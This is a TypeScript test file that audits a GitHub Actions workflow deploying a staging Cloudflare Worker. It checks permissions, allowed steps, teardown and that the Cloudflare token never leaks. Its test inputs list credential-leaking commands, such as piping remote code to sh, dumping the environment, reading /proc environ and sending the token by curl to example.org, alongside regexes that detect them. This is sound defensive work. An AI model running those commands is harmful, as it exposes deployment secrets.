// measure-sealed.yml deploys a Worker to the production account for a measurement (#534). These tests keep it from
// touching production, from running on its own, from leaving its resources behind, and from letting the measured ref's
// code near the Cloudflare token.
import assert from 'node:assert/strict';
import fs from 'node:fs';
import { describe, it } from 'node:test';
import { assertGeneratedConfig, productionNames, readJsonc } from '../../scripts/measure-sealed-lib.ts';
import { commands, workflowJobs } from './workflow.ts';

/** Asserts both strings exist and the first comes before the second, so a removed one fails and does not pass as -1. */
function before(text: string, a: string, b: string, last = false): void {
  const i = last ? text.lastIndexOf(a) : text.indexOf(a);
  const j = text.indexOf(b);
  assert.ok(i >= 0, `missing: ${a}`);
  assert.ok(j >= 0, `missing: ${b}`);
  assert.ok(i < j, `${a} must come before ${b}`);
}

const WORKFLOW = fs.readFileSync(new URL('../../.github/workflows/measure-sealed.yml', import.meta.url), 'utf8');
const WRANGLER = fs.readFileSync(new URL('../../wrangler.jsonc', import.meta.url), 'utf8');
const jobs = workflowJobs(WORKFLOW);
const job = (name = 'measure'): string => jobs.get(name)!;
/** The jobs that hold the Cloudflare token: the measurement and the cleanup. */
const TOKEN_JOBS = ['measure', 'finish'];
const triggers = (): string => WORKFLOW.slice(WORKFLOW.indexOf('\non:\n'), WORKFLOW.indexOf('\npermissions:'));
/** The steps of a job block, each from its dash line. */
const stepsOf = (block: string): string[] => block.split(/\n {6}- /).slice(1);
const TOKEN_ENV = /CLOUDFLARE_API_TOKEN: \$\{\{ secrets\.CLOUDFLARE_MEASURE_TOKEN \}\}/;

/** The permissions mapping of a workflow text, as the lines under its top-level `permissions:`. */
function workflowPermissions(text: string): string[] {
  const start = text.indexOf('\npermissions:\n');
  if (start < 0) return [];
  // To the next top-level key, so a blank line or a comment inside the block hides nothing.
  const rest = text.slice(start + '\npermissions:\n'.length);
  const end = rest.search(/^[^\s#]/m);
  return (end < 0 ? rest : rest.slice(0, end)).split('\n').map((l) => l.trim()).filter((l) => l && !l.startsWith('#'));
}

/**
 * What a run block does with a Cloudflare credential beyond the one use that the workflow allows: testing that it is not
 * empty. Every other mention of a credential variable, in any form and any case, is a leak this test reports.
 */
function credentialLeaks(block: string): string[] {
  const allowed = [
    '[ -n "$CLOUDFLARE_API_TOKEN" ] || missing="$missing CLOUDFLARE_MEASURE_TOKEN"',
    '[ -n "$CLOUDFLARE_ACCOUNT_ID" ] || missing="$missing CLOUDFLARE_ACCOUNT_ID"',
    'CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_MEASURE_TOKEN }}',
    'CLOUDFLARE_ACCOUNT_ID: ${{ secrets.CLOUDFLARE_ACCOUNT_ID }}',
  ];
  // Naming a credential is a leak, and so is dumping the whole environment, which holds them all.
  const dump = /(^|[;&|(]\s*|\s)(env|printenv|export(?:\s+-p)?|(?:declare|typeset)(?:\s+-[pxf])?|set)\s*($|[|;&>)])|\/proc\/\S*environ|process\.env\b(?!\.)|\bos\.environ\b/;
  return commands(block).split('\n').map((l) => l.trim()).filter((l) => !allowed.includes(l) && (/cloudflare_(api_token|account_id|measure_token)/i.test(l) || dump.test(l)));
}

describe('the jobs', () => {
  it('are build, socket, measure and finish, so no other job escapes the checks below', () => {
    assert.deepEqual([...jobs.keys()], ['build', 'socket', ...TOKEN_JOBS]);
  });
});

describe('the triggers', () => {
  it('is workflow_dispatch alone, with a ref input', () => {
    assert.match(triggers(), /workflow_dispatch:/);
    assert.match(triggers(), /\n {6}ref:\n/);
    const events = [...triggers().matchAll(/^ {2}([\w-]+):/gm)].map((m) => m[1]);
    assert.deepEqual(events, ['workflow_dispatch'], 'no other event may start the job');
  });
  it('cancels a run it replaces, and runs the jobs that hold the token in the cloudflare environment', () => {
    assert.match(WORKFLOW, /concurrency:\n {2}group: measure-sealed\n {2}cancel-in-progress: true/);
    for (const n of TOKEN_JOBS) assert.match(job(n), /environment: cloudflare/, n);
  });
  it('only reads the repository, and no job asks for more', () => {
    assert.deepEqual(workflowPermissions(WORKFLOW), ['contents: read', 'actions: read']);
    assert.match('    permissions: write-all\n    steps:\n', /(^|\n) {4}permissions:/, 'the pattern sees a block written as the first key');
    for (const [name, block] of jobs) assert.doesNotMatch(block, /(^|\n) {4}permissions:/, `${name}: a job-level block would override the workflow's`);
  });
  it('fails the permissions check on an extra scope, such as id-token: write, and on a write scope', () => {
    const base = ['contents: read', 'actions: read'];
    const withBlock = (lines: string): string => WORKFLOW.replace('permissions:\n  # `actions: read` lets the two jobs that wait for an artifact list and download the artifacts of this run, and nothing else.\n  contents: read\n  actions: read\n', `permissions:\n${lines}`);
    assert.deepEqual(workflowPermissions(withBlock('  contents: read\n  actions: read\n')), base);
    for (const bad of ['  contents: read\n  actions: read\n  id-token: write\n', '  contents: write\n  actions: read\n', '  contents: read\n  actions: write\n', '  contents: read\n', '  contents: read\n  actions: read\n\n  # a note\n  id-token: write\n', '  contents: read\n  actions: read\n# a note at column 0\n  id-token: write\n']) {
      assert.notDeepEqual(workflowPermissions(withBlock(bad)), base, bad);
    }
    assert.deepEqual(workflowPermissions(withBlock('')), [], 'a missing block is no pass');
  });
});

describe('production', () => {
  const names = productionNames(readJsonc(WRANGLER));
  it('knows the names it must keep away from', () => {
    for (const n of ['app', 'your-attention-files', 'your_attention_usage', 'REPLACE_WITH_KV_NAMESPACE_ID']) assert.ok(names.includes(n), n);
  });
  it('is never named, or reached through its secrets, in any step of any job', () => {
    for (const [name, block] of jobs) {
      const run = commands(block);
      for (const n of names.filter((x) => x !== 'REPLACE_WITH_KV_NAMESPACE_ID')) assert.ok(!new RegExp(`(^|[^\\w-])${n}([^\\w-]|$)`).test(run), `${name} names ${n}`);
      for (const secret of ['secrets.CLOUDFLARE_API_TOKEN', 'secrets.INBOX_ID_SECRET', 'secrets.OWNER_TOKEN', 'vars.KV_NAMESPACE_ID']) assert.ok(!run.includes(secret), `${name} uses ${secret}`);
    }
    for (const n of TOKEN_JOBS) assert.ok(!commands(job(n)).includes('wrangler.jsonc'), `${n} reads the production wrangler.jsonc`);
  });
  it('gives wrangler the generated file, in every call that deploys or sets a secret', () => {
    const run = commands(job());
    const calls = [...run.matchAll(/"\$MEASURE_WRANGLER" (deploy|secret put|delete)[^\n]*/g)];
    assert.equal(calls.length, 2, 'a deploy and a secret put');
    for (const m of calls) assert.match(m[0], /-c wrangler\.measure\.jsonc/, m[0]);
    assert.doesNotMatch(run, /sed -i/);
  });
  it('checks the generated file before each wrangler call', () => {
    const run = commands(job());
    before(run, 'measure-sealed.ts check', 'MEASURE_WRANGLER" deploy');
    // A check of its own sits between the deploy and the secret put, so deleting it from the secret step fails here.
    const between = run.slice(run.indexOf('MEASURE_WRANGLER" deploy'), run.indexOf('MEASURE_WRANGLER" secret put'));
    assert.match(between, /measure-sealed\.ts check/);
  });
  it('uses the measurement\'s own token and no other', () => {
    for (const n of TOKEN_JOBS) assert.match(job(n), TOKEN_ENV, n);
    assert.equal([...WORKFLOW.matchAll(/secrets\.(\w+)/g)].map((m) => m[1]).filter((n, i, a) => a.indexOf(n) === i).sort().join(), 'CLOUDFLARE_ACCOUNT_ID,CLOUDFLARE_MEASURE_TOKEN');
  });
});

describe('the generated file', () => {
  const prod = productionNames(readJsonc(WRANGLER));
  const staging = { name: 'your-attention-measure-12', main: 'measured/dist/worker.js', assets: { directory: 'measured/assets' }, kv_namespaces: [{ binding: 'INVITES', id: 'x' }] };
  it('passes when it names a staging Worker and deploys the downloaded bundle', () => assertGeneratedConfig(JSON.stringify(staging), prod));
  it('refuses the production name, a name off the pattern, and a bucket or route', () => {
    for (const bad of [{ name: 'app' }, { name: 'your-attention-measure-' }, { ...staging, r2_buckets: [] }, { ...staging, routes: ['x'] }, { ...staging, x: 'your-attention-files' }]) {
      assert.throws(() => assertGeneratedConfig(JSON.stringify(bad), prod), /refusing|names|binds/, JSON.stringify(bad));
    }
  });
  it('passes a bucket of the run\'s own, and refuses any other bucket', () => {
    const bucket = (b: object) => JSON.stringify({ ...staging, r2_buckets: [{ binding: 'FILES', ...b }] });
    assertGeneratedConfig(bucket({ bucket_name: 'your-attention-measure-12' }), prod);
    for (const bad of [{ bucket_name: 'your-attention-files' }, { bucket_name: 'your-attention-measure-13' }, { bucket_name: 'your-attention-measure-123' }, { bucket_name: 'your-attention-measure-12-files' }, { bucket_name: 'your-attention-measure-12', preview_bucket_name: 'shared' }]) {
      assert.throws(() => assertGeneratedConfig(bucket(bad), prod), /names|binds/, JSON.stringify(bad));
    }
  });
  it('refuses a main or an assets directory that points into a checkout of the ref', () => {
    for (const bad of [{ ...staging, main: 'src/cloudflare/worker.ts' }, { ...staging, main: '../target/dist/worker.js' }, { ...staging, assets: { directory: '.cloudflare/assets' } }]) {
      assert.throws(() => assertGeneratedConfig(JSON.stringify(bad), prod), /main|assets/, JSON.stringify(bad));
    }
  });
});

/** The lines of every `env:` block written at job level (four spaces), wherever it sits in the job, before or after `steps:`. */
function jobLevelEnv(block: string): string {
  const out: string[] = [];
  let inside = false;
  for (const line of block.split('\n')) {
    if (/^ {4}\S/.test(line)) inside = /^ {4}env:/.test(line);
    else if (inside) out.push(line);
  }
  return out.join('\n');
}

/** A shell trace in any spelling, and the debug switches of the runner. A trace echoes the token test with the token expanded. */
const TRACE = /\bset\s+-\w*x|\bset\s+-o\s+xtrace|\b(?:ba)?sh\s+-\w*x|--debug|ACTIONS_STEP_DEBUG|RUNNER_DEBUG/;

/** Every command line of the run steps of a job, whether the step has `run: cmd` or a `run: |` block. */
function runLines(block: string): string[] {
  const out: string[] = [];
  const lines = block.split('\n');
  for (let i = 0; i < lines.length; i++) {
    const m = /^(\s+)(?:- )?run:\s*(.*)$/.exec(lines[i]!);
    if (!m) continue;
    if (m[2] !== '|') { out.push(m[2]!.trim()); continue; }
    const indent = m[1]!.length;
    for (i++; i < lines.length && (lines[i]!.trim() === '' || /^\s*/.exec(lines[i]!)![0].length > indent); i++) if (lines[i]!.trim() && !lines[i]!.trim().startsWith('#')) out.push(lines[i]!.trim());
    i--;
  }
  return out;
}

/** What a token job may run: the install, the measuring script, wrangler through its variable, and the credential check. */
const ALLOWED_RUN: RegExp[] = [
  /^npm ci$/,
  /^node scripts\/measure-sealed\.ts [a-z-]+( \| "\$MEASURE_WRANGLER" secret put INBOX_ID_SECRET -c wrangler\.measure\.jsonc)?$/,
  /^missing=""$/, /^\[ -n "\$[A-Z_]+" \] \|\| missing="\$missing [A-Z_]+"$/, /^if \[ -n "\$missing" \]; then echo "::error::[^"]*"; exit 1; fi$/,
  /^if ! "\$MEASURE_WRANGLER" deploy -c wrangler\.measure\.jsonc --var MODE:hosted --var "COMMIT:\$\{GITHUB_SHA_MEASURED\}" > deploy\.log 2>&1; then$/,
  /^bash scripts\/wait-artifact\.sh "socket-key-\$\{GITHUB_RUN_ID\}" "\$RUNNER_TEMP\/peer" \d+ socket$/,
  /^tail -30 deploy\.log$/, /^exit 1$/, /^fi$/, /^grep -E "[^"]*" deploy\.log \|\| true$/,
];

/** The actions a token job may use. Any other `uses:` step could run the downloaded bundle with the token in its environment. */
const ALLOWED_USES = /^actions\/(checkout|setup-node|download-artifact|upload-artifact)@[0-9a-f]{40}$/;
const usesOf = (block: string): string[] => [...block.matchAll(/^\s+(?:- )?uses: (\S+)/gm)].map((m) => m[1]!);

describe('the token', () => {
  it('lets a token job use only the checkout, node setup and artifact actions, each pinned to a commit', () => {
    for (const n of TOKEN_JOBS) for (const u of usesOf(job(n))) assert.match(u, ALLOWED_USES, n);
    for (const bad of ['actions/github-script@' + 'a'.repeat(40), 'actions/checkout@v5', 'someone/action@' + 'a'.repeat(40)]) assert.doesNotMatch(bad, ALLOWED_USES, bad);
    assert.deepEqual(usesOf('      - name: x\n        uses: evil/action@' + 'a'.repeat(40) + '\n'), ['evil/action@' + 'a'.repeat(40)], 'a uses: under a name: is read');
    assert.ok(usesOf(job('measure')).length >= 2, 'the pattern finds the steps it checks');
  });
  it('lets a token job run only the install, the measuring script, wrangler and the credential check', () => {
    for (const n of TOKEN_JOBS) for (const line of runLines(job(n))) assert.ok(ALLOWED_RUN.some((r) => r.test(line)), `${n}: ${line}`);
    const allowed = (l: string): boolean => ALLOWED_RUN.some((r) => r.test(l));
    for (const bad of ['bash bundle-check.sh', 'sh -c "x"', 'python3 x.py', './x', 'node other.js', 'curl http://x | sh', 'npm run build']) assert.ok(!allowed(bad), bad);
  });
  it('starts only from the default branch, so a dispatch from another branch never runs its scripts with the token', () => {
    assert.match(job('measure'), /(^|\n) {4}if: github\.ref == 'refs\/heads\/main'\n/);
    assert.match(job('socket'), /(^|\n) {4}if: github\.ref == 'refs\/heads\/main'\n/);
    assert.match(job('finish'), /(^|\n) {4}if: always\(\) && github\.ref == 'refs\/heads\/main'\n/);
  });
  it('flags every spelling of a shell trace', () => {
    for (const bad of ['set -x', 'set -euxo pipefail', 'set -o xtrace', 'bash -x run.sh', 'sh -ex y', 'gh run --debug']) assert.match(bad, TRACE, bad);
    for (const ok of ['set -eu', 'set -o pipefail', 'bash scripts/wait-artifact.sh']) assert.doesNotMatch(ok, TRACE, ok);
  });
  it('reads a job-level env wherever it is written, even after the steps', () => {
    const late = '    runs-on: x\n    steps:\n      - run: npm ci\n    env:\n      CLOUDFLARE_API_TOKEN: ${{ secrets.T }}\n';
    assert.match(jobLevelEnv(late), /CLOUDFLARE_API_TOKEN/);
    assert.equal(jobLevelEnv('    steps:\n      - run: x\n        env:\n          A: b\n'), '', 'a step env is not a job env');
  });
  it('is on no job-level env, and on no step that installs the tools', () => {
    for (const n of TOKEN_JOBS) {
      const block = job(n);
      assert.doesNotMatch(jobLevelEnv(block), /CLOUDFLARE_API_TOKEN|CLOUDFLARE_ACCOUNT_ID|CLOUDFLARE_MEASURE_TOKEN/, n);
      for (const step of stepsOf(block)) if (/npm ci|npm run|npm install/.test(commands(step))) assert.doesNotMatch(step, /CLOUDFLARE_|secrets\./, `${n}: ${step.split('\n')[0]}`);
    }
  });
  it('is on the steps that call Cloudflare', () => {
    const named = (job_: string, name: string): string => stepsOf(job(job_)).find((x) => x.split('\n')[0] === `name: ${name}`)!;
    for (const [j, name] of [['measure', 'delete what an earlier run left, and prepare the staging resources'], ['measure', 'deploy the staging Worker'], ['measure', 'set the inbox address key of the staging Worker'], ['measure', 'measure'], ['finish', 'delete the staging resources']]) {
      const step = named(j!, name!);
      assert.ok(step, name);
      assert.match(step, TOKEN_ENV, name);
    }
  });
  it('reaches no job that runs code of the measured ref', () => {
    assert.doesNotMatch(job('build'), /secrets\.|CLOUDFLARE_|environment:/, 'build holds no secret and no environment');
    for (const n of TOKEN_JOBS) {
      const block = job(n);
      assert.doesNotMatch(block, /path: target|working-directory: target|\n\s+(ref|repository):/, `${n} checks out or runs the ref`);
      // The ref's name reaches the job only as a label for the summary, in an env value and never in a script.
      for (const l of block.split('\n').filter((x) => x.includes('inputs.ref'))) assert.match(l, /^\s+MEASURE_REF: \$\{\{ inputs\.ref \}\}$/, `${n}: ${l}`);
      assert.doesNotMatch(commands(block), /npm run|npm install|npm i\b|npm exec|npx\b|\bnode (?!scripts\/measure-sealed\.ts )/, `${n} runs more than the measuring script and the tools' install`);
      for (const m of commands(block).matchAll(/\bnpm \w+/g)) assert.equal(m[0], 'npm ci', `${n}: ${m[0]}`);
    }
  });
  it('refuses a checkout of another repository in a token job', () => {
    assert.match('        with:\n          repository: other/repo\n', /ref:|path:|repository:/);
    assert.match('    steps:\n      - uses: actions/checkout@x\n        with:\n          repository: other/repo\n', /\n\s+(ref|repository):/);
  });
  it('checks out the ref in the build and socket jobs alone, and no job with the token does', () => {
    const checkouts = (n: string): number => [...job(n).matchAll(/uses: actions\/checkout@/g)].length;
    assert.equal(checkouts('build'), 1);
    assert.equal(checkouts('socket'), 2, 'the workflow\'s own commit and the ref');
    for (const n of ['build', 'socket']) assert.match(job(n), /ref: \$\{\{ inputs\.ref \}\}/, n);
    for (const n of TOKEN_JOBS) assert.equal(checkouts(n), 1, n);
    for (const n of TOKEN_JOBS) {
      const block = job(n);
      const co = /uses: actions\/checkout@[^\n]*\n\s+with:\n((?:\s{10}[^\n]*\n)+)/.exec(block)![1]!;
      assert.doesNotMatch(co, /ref:|path:|repository:/, `${n}: its checkout takes the commit the workflow runs from, at the root`);
    }
  });
  it('runs wrangler from this workflow\'s own checkout, never the ref\'s node_modules', () => {
    const run = commands(job());
    assert.doesNotMatch(run, /\bnpx\b/);
    assert.match(job(), /MEASURE_WRANGLER: \$\{\{ github\.workspace \}\}\/node_modules\/\.bin\/wrangler/);
    for (const m of run.matchAll(/wrangler\b[^\n]*/g)) assert.ok(/MEASURE_WRANGLER|measure-sealed|MEASURE/.test(m[0]) || !/^wrangler (deploy|secret|tail)/.test(m[0]), m[0]);
  });
  it('installs the tools before it writes a secret to the runner', () => {
    before(job(), 'name: install the tools', 'measure-sealed.ts prepare');
  });
  it('downloads what the build job uploaded, under the same name', () => {
    const up = /upload-artifact@[^\n]*\n\s+with:\n\s+name: ([^\n]+)/.exec(job('build'))![1];
    const down = /download-artifact@[^\n]*\n\s+with:\n\s+name: ([^\n]+)/.exec(job())![1];
    assert.equal(up, down);
    assert.match(job('measure'), /(^|\n) {4}needs: build\n/, 'measure waits for build alone, never for the socket job');
    assert.doesNotMatch(job('build') + job('socket'), /(^|\n) {4}needs:/, 'build and socket depend on nothing, so they start together');
  });
});

describe('the socket job', () => {
  const socket = (): string => job('socket');
  it('holds no Cloudflare token, no secret, no environment and no output', () => {
    assert.doesNotMatch(socket(), /secrets\.|CLOUDFLARE_|environment:|\n {4}outputs:/);
    assert.equal(jobLevelEnv(socket()).trim(), '', 'a job-level env would reach the step that runs the ref\'s client');
    assert.match(jobLevelEnv('    steps:\n      - run: x\n    env:\n      GH_TOKEN: ${{ github.token }}\n'), /GH_TOKEN/);
    assert.deepEqual(credentialLeaks(socket()), []);
  });
  it('installs nothing and runs only the measuring script, the wait script and the holder', () => {
    const run = commands(socket());
    assert.doesNotMatch(run, /\bnpm\b|\bnpx\b|\bpnpm\b|\byarn\b/);
    for (const m of run.matchAll(/\bnode (\S+)( \S+)?/g)) assert.match(`${m[1]}${m[2] ?? ''}`, /^scripts\/measure-sealed\.ts (socket-holder|socket-run)$/, m[0]);
    for (const m of run.matchAll(/\bbash (\S+)/g)) assert.equal(m[1], 'scripts/wait-artifact.sh');
  });
  it('gives the run\'s own token to the wait step alone, and reads nothing of the ref in a script', () => {
    for (const n of ['socket', 'measure']) for (const step of stepsOf(job(n))) {
      if (/GH_TOKEN/.test(step)) assert.match(step, /wait-artifact\.sh/, `${n}: ${step.split('\n')[0]}`);
      if (/wait-artifact\.sh/.test(step)) assert.match(step, /GH_TOKEN: \$\{\{ github\.token \}\}/, n);
    }
    assert.doesNotMatch(commands(socket()), /target\//, 'the ref is read by the client of the checks, never named in a command of the workflow');
  });
  it('uploads the public key and the facts, and nothing else', () => {
    const uploads = [...socket().matchAll(/upload-artifact@[^\n]*\n(?:\s+if: [^\n]*\n)?\s+with:\n\s+name: ([^\n]+)\n\s+path: ([^\n]+)/g)].map((m) => [m[1], m[2]]);
    assert.deepEqual(uploads, [['socket-key-${{ github.run_id }}', '${{ runner.temp }}/socket/public'], ['socket-facts-${{ github.run_id }}', '${{ runner.temp }}/socket/facts']]);
  });
  it('waits for the box of the measure job under the name that job uploads it, and the measure job for the key', () => {
    const box = /name: (socket-box-[^\n]+)\n\s+path: \$\{\{ runner\.temp \}\}\/box/.exec(job('measure'))![1]!;
    assert.equal(box, 'socket-box-${{ github.run_id }}');
    assert.match(socket(), /wait-artifact\.sh "socket-box-\$\{GITHUB_RUN_ID\}" "\$RUNNER_TEMP\/socket\/peer" \d+ measure/);
    assert.match(job('measure'), /wait-artifact\.sh "socket-key-\$\{GITHUB_RUN_ID\}" "\$RUNNER_TEMP\/peer" \d+ socket/);
    const minutes = (n: string): number => Number(/timeout-minutes: (\d+)/.exec(job(n))![1]);
    const boxWait = Number(/socket-box-[^\n]*" \d+/.exec(job('socket'))![0].match(/(\d+)$/)![1]);
    assert.ok(boxWait >= minutes('build') + 10, 'the box wait outlasts the build job and the first steps of the measure job');
    assert.ok(boxWait + 15 <= minutes('socket'), 'the socket job has time for its checks after the box arrives');
    for (const m of WORKFLOW.matchAll(/wait-artifact\.sh "[^"]+" "[^"]+" (\d+)/g)) assert.ok(Number(m[1]) > 0 && Number(m[1]) <= minutes('socket'), `a bounded wait: ${m[0]}`);
  });
  it('keeps the tail up through the socket window: the tail starts before the box is published', () => {
    before(job('measure'), 'measure-sealed.ts tail-start', 'name: seal the socket inbox');
    before(job('measure'), 'name: seal the socket inbox', 'measure-sealed.ts run');
  });
});

describe('the workflow above its jobs', () => {
  it('names no credential and sets no env, so no job inherits one, the build job above all', () => {
    const above = commands(WORKFLOW.slice(0, WORKFLOW.indexOf('\njobs:\n')));
    assert.doesNotMatch(above, /secrets\.|cloudflare_(api_token|account_id|measure_token)|\n(env|defaults):/i);
    assert.match('name: x\nenv:\n  CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_MEASURE_TOKEN }}\n', /secrets\.|\nenv:/, 'the pattern would catch a top-level env');
  });
});

describe('the credential variables', () => {
  it('appear in a run block only to test that they are not empty', () => {
    for (const [name, block] of jobs) assert.deepEqual(credentialLeaks(block), [], name);
  });
  it('would fail on printf, cat, tee, a lowercase name, braces or an argument to any command', () => {
    for (const leak of [
      `printf '%s\\n' "$CLOUDFLARE_API_TOKEN"`, 'env | sort', 'env', 'printenv', 'export', 'export -p', 'declare -p', 'declare', 'typeset', 'typeset -x', 'set', 'cat /proc/$$/environ', 'node -e "console.log(process.env)"', 'echo "$CLOUDFLARE_API_TOKEN"', 'cat <<< "$CLOUDFLARE_API_TOKEN"', 'echo $CLOUDFLARE_API_TOKEN | tee token.txt',
      'echo "$cloudflare_api_token"', 'echo "${CLOUDFLARE_API_TOKEN}"', 'curl -H "authorization: $CLOUDFLARE_API_TOKEN" https://example.org', 'printenv CLOUDFLARE_MEASURE_TOKEN',
      'echo "${{ secrets.CLOUDFLARE_MEASURE_TOKEN }}"',
    ]) {
      assert.notDeepEqual(credentialLeaks(`      - run: |\n          ${leak}\n`), [], leak);
    }
  });
  it('lets the two non-empty tests and the env mappings through', () => {
    assert.deepEqual(credentialLeaks('          [ -n "$CLOUDFLARE_API_TOKEN" ] || missing="$missing CLOUDFLARE_MEASURE_TOKEN"\n          CLOUDFLARE_ACCOUNT_ID: ${{ secrets.CLOUDFLARE_ACCOUNT_ID }}\n'), []);
  });
  it('never turns on a shell trace or a debug log', () => {
    assert.doesNotMatch(commands(WORKFLOW), TRACE);
  });
});

describe('where the scripts come from', () => {
  it('runs the measuring scripts from the workflow\'s own commit, at the root of its checkout', () => {
    for (const n of TOKEN_JOBS) for (const m of commands(job(n)).matchAll(/node (\S*measure-sealed\.ts)/g)) assert.equal(m[1], 'scripts/measure-sealed.ts', n);
  });
  it('prints both commits in the summary', () => {
    assert.match(fs.readFileSync(new URL('../../scripts/measure-sealed-lib.ts', import.meta.url), 'utf8'), /Measuring scripts from commit/);
    assert.match(fs.readFileSync(new URL('../../scripts/measure-sealed.ts', import.meta.url), 'utf8'), /toolCommit: process\.env\['GITHUB_SHA'\]/);
  });
  it('takes the measured commit from the build job, which exports it from a step that writes it', () => {
    assert.match(job('build'), /outputs:\n {6}commit: \$\{\{ steps\.commit\.outputs\.commit \}\}/);
    assert.match(job('build'), /id: commit\n\s+run: echo "commit=\$\(git rev-parse HEAD\)" >> "\$GITHUB_OUTPUT"/);
    assert.match(job('measure'), /GITHUB_SHA_MEASURED: \$\{\{ needs\.build\.outputs\.commit \}\}/);
  });
});

describe('the end of the run', () => {
  it('judges the socket checks and deletes what the run made, in a job that runs after a failure or a timeout of measure', () => {
    const finish = job('finish');
    assert.match(finish, /needs: \[build, socket, measure\]/);
    assert.match(finish, /\n {4}if: always\(\)/);
    assert.deepEqual(commands(finish).match(/node scripts\/measure-sealed\.ts [\w-]+/g), ['node scripts/measure-sealed.ts judge', 'node scripts/measure-sealed.ts teardown']);
  });
  it('ends the tail, then uploads what it wrote, then deletes the Worker, each after a failed step too', () => {
    const steps = stepsOf(job('measure'));
    const at = [/measure-sealed\.ts tail-stop/, /upload-artifact@[\s\S]*name: socket-tail-[\s\S]*path: \$\{\{ runner\.temp \}\}\/tail-out/, /measure-sealed\.ts teardown/]
      .map((pattern) => steps.findIndex((s) => pattern.test(commands(s))));
    assert.ok(at.every((i) => i >= 0), `a step is missing: ${at}`);
    assert.deepEqual(at, [...at].sort((a, b) => a - b), 'tail-stop, upload, teardown');
    for (const i of at) assert.match(commands(steps[i]!), /(^|\n)\s*if: always\(\)/, steps[i]!.split('\n')[0]);
    before(job('measure'), 'measure-sealed.ts tail-start', 'name: seal the socket inbox');
  });
  it('also tears down as the last step of measure, under always(), since a cancelled run may never reach finish', () => {
    const steps = stepsOf(job('measure'));
    const last = steps[steps.length - 1]!;
    assert.match(last, /if: always\(\)/);
    assert.match(last, /measure-sealed\.ts teardown/);
    assert.match(last, TOKEN_ENV);
    assert.equal(steps.filter((x) => /teardown/.test(x)).length, 1);
  });
});
